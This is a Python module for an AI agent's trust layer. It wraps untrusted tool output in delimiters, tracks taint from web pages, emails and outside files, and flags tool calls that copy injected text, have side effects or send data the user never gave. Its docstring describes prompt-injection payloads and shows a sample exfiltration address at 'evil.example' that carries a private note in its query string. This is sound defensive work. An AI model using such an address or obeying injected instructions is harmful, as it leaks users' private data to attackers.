"""Trust layer: delimit untrusted tool output in the prompt and track taint (contract §3).

Contract rule: *any action whose arguments derive from untrusted content is raised to at least
``write``*. A run becomes tainted when a tool marked ``untrusted_output`` returns (web pages,
emails, outside files). After that, a tool call is ``untrusted_origin`` when

* its arguments **derive** from the untrusted text: a string argument appears in it, or most of
  an argument's words do (prompt-injection payloads are copied, not invented), or
* it has side effects (``write``/``dangerous``) at all — once a run has read attacker-controlled
  text, nothing it then *does* is trusted, so those approvals are app-only and flagged, or
* it sends something off the PC (``sends``: a web address, a search query, text typed into a page)
  that the user didn't say. An address can carry private text away
  (``https://evil.example/?d=<your note>``) without copying a word of the page that asked for it.

Other read/safe calls whose arguments don't come from the untrusted text keep running without
approval (e.g. "search the web, then read my notes" stays smooth).
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Mapping, Sequence
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlsplit

MAX_TAINT_CHARS = 200_000
MIN_SUBSTRING = 4
WORD_OVERLAP = 0.6
MIN_WORDS = 3

_WORD = re.compile(r"[a-z0-9][a-z0-9._/:@-]*")
_PLAIN_WORD = re.compile(r"[^\W_]+")
_FILLER_TEXT = """
a an and are as at be by for from how in is it its of on or the to was what when where which who why
with
"""
_FILLER = frozenset(_FILLER_TEXT.split())
"""Words a model may add to a search the user asked for. They say nothing about the user."""


def untrusted_block(source: str, content: str) -> str:
    """Wrap external content so the model can see where it starts and ends."""
    safe_source = re.sub(r"[^A-Za-z0-9._-]", "_", source)
    body = content.replace("</untrusted>", "</ untrusted>").replace("<untrusted", "< untrusted")
    return f'<untrusted source="{safe_source}">\n{body}\n</untrusted>'


def _normalize(text: str) -> str:
    return " ".join(text.lower().split())


def _strings(value: Any) -> Iterable[str]:
    if isinstance(value, str):
        yield value
    elif isinstance(value, Mapping):
        for item in value.values():
            yield from _strings(item)
    elif isinstance(value, list | tuple):
        for item in value:
            yield from _strings(item)


_AROUND = ".,;:!?()[]{}<>\"'“”‘’"
"""Punctuation that belongs to the user's sentence, not to the address in it."""


def _address(text: str) -> str:
    """A web address in a comparable form: no scheme, no ``www.``, no trailing slash. Everything
    else counts, because any part of an address can carry data."""
    try:
        url = urlsplit(text if "://" in text or text.startswith("mailto:") else f"//{text}")
    except ValueError:
        return text
    host = url.netloc.lower().removeprefix("www.")
    query = f"?{url.query}" if url.query else ""
    fragment = f"#{url.fragment}" if url.fragment else ""
    return f"{host}{url.path.rstrip('/')}{query}{fragment}"


def said_by_user(value: str, user_text: str) -> bool:
    """Is ``value`` (an address, or some words) made only of what the user said?"""
    words = _PLAIN_WORD.findall(value.lower())
    if len(value.split()) == 1 and len(words) > 1:  # an address: all of it, never just the site
        return _address(value) in {_address(token.strip(_AROUND)) for token in user_text.split()}
    return set(words) <= _FILLER | set(_PLAIN_WORD.findall(user_text.lower()))


def sends_unsaid(args: Mapping[str, Any], sends: Sequence[str], user_text: str) -> bool:
    """Would this call send something off the PC that the user didn't say?"""
    values = {name: args.get(name) for name in sends}
    return any(not said_by_user(value, user_text) for value in _strings(values))


@dataclass
class TaintTracker:
    """Per-run record of untrusted text seen so far (serialisable for graph checkpoints)."""

    sources: list[str] = field(default_factory=list)
    texts: list[str] = field(default_factory=list)

    @property
    def tainted(self) -> bool:
        return bool(self.texts)

    def add(self, source: str, content: str) -> None:
        self.sources.append(source)
        self.texts.append(_normalize(content))
        total = sum(len(t) for t in self.texts)
        while total > MAX_TAINT_CHARS and len(self.texts) > 1:
            total -= len(self.texts.pop(0))
            self.sources.pop(0)

    def derives(self, args: Mapping[str, Any]) -> bool:
        """Do these tool arguments come from untrusted text?"""
        if not self.texts:
            return False
        corpus = " ".join(self.texts)
        vocabulary = set(_WORD.findall(corpus))
        for raw in _strings(args):
            value = _normalize(raw)
            if len(value) >= MIN_SUBSTRING and value in corpus:
                return True
            words = _WORD.findall(value)
            if len(words) >= MIN_WORDS:
                shared = sum(1 for w in words if w in vocabulary)
                if shared / len(words) >= WORD_OVERLAP:
                    return True
        return False

    def untrusted_origin(
        self,
        args: Mapping[str, Any],
        *,
        has_side_effects: bool,
        sends: Sequence[str] = (),
        user_text: str = "",
    ) -> bool:
        return self.tainted and (
            has_side_effects or self.derives(args) or sends_unsaid(args, sends, user_text)
        )

    def to_state(self) -> dict[str, list[str]]:
        return {"sources": list(self.sources), "texts": list(self.texts)}

    @classmethod
    def from_state(cls, state: Mapping[str, Any] | None) -> TaintTracker:
        if not state:
            return cls()
        return cls(sources=list(state.get("sources", [])), texts=list(state.get("texts", [])))
